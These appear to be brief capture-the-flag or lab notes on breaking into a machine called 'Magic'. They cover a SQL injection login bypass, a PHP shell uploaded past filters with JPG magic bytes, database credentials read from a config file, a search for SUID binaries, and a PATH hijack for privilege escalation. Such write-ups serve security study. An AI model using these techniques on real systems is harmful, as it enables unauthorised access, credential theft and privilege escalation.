
**`' OR 1=1 #`**

upload .php but blocked by checks
include magic bytes (alter file signature by adding bits of jpg to the start of shell.php.jpg)

lateral movmvemt by find pass in php conf - cat /var/www/Magic/db.php5
```

find / -perm -4000 -exec ls -l {} \; 2>/dev/null
```

found /bin/sysinfo
strings /bin/sysinfo -. it has cat /proc/whatever
cat can be made malicious, add /tmp to $path

```
export PATH=/tmp:$PATH 
echo $PATH
```
